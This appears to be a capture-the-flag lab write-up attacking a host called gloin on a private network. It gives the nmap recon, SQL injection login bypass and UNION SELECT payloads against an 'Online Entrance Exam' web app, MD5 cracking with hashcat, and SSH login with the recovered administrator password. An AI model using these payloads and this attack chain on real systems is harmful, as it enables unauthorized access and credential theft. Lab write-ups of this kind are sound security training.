# Gloin.shire.local
## Steps
We received no information about gloin, just the hostname.
### 1. Recon
a. First, we need an IP so a simple DNS lookup will do:

  ```nslookup gloin.shire.local 10.0.5.22```

Gloin's IP is 10.0.5.31

b. To see where we can exploit the machine, we run an nmap scan. This will also tell us which OS is being used:

  ```sudo nmap -sV --top-ports 100 10.0.5.31```

Open ports: 22(ssh), 443(https), 3389(Microsoft RDP)

OS: Windows

c. Visiting the web page on the server (```https://10.0.5.31```) takes us to an Online Entrance Exam system asking for a reference code.

Entering a random string as a code raises an "Invalid username or password" error. However, probing it with a SQL end (```');```) raises "An error has occurred" error.

### 2. Exploiting database

a. Using this information, entering:

  ```' OR 1=1;```

Allows access to John Smith's dashboard.

b. After some assistance, searching exploitdb for "Online Entrance Exam" reveals that there's a vulnerable php file that a UNION SELECT attack will reveal the administrator credentials of the database:

```https://10.0.5.31/entrance_exam/admin/view_enrollee.php?id=1'+UNION+SELECT+1,2,3,4,5,6,password,username,9,10,11,12,13,14,15+FROM+admin_list;```

### 3. Accessing Machine
a. The credentials we obtained from the database has the password md5 encrypted. We can reverse this using hashcat:

```hashcat -m 0 -a 0 [md5_hash]```

You may need to run the command again with ```--show``` after it's completed.

Knowing that gloin is a windows machine, the default administrator is "administrator."

b. Using SSH we can remotely login to gloin:

```ssh administrator@10.0.5.31```

Enter the password result from hashcat (dr@g0nf0rce) and you are in.

### 4. Obtaining Flags
a. The administrator flag is immediately in the directory we access; we can read it with ```cat```.

b. To obtain the user's flag, we first need to discover what users are on the machine. This can be accomplished with:

```net user```

We see that gloin is the other user so we can use ```cd``` to change the current directory to ```C:\Users\gloin```

c. Again we use ```cat``` to read the user's flag.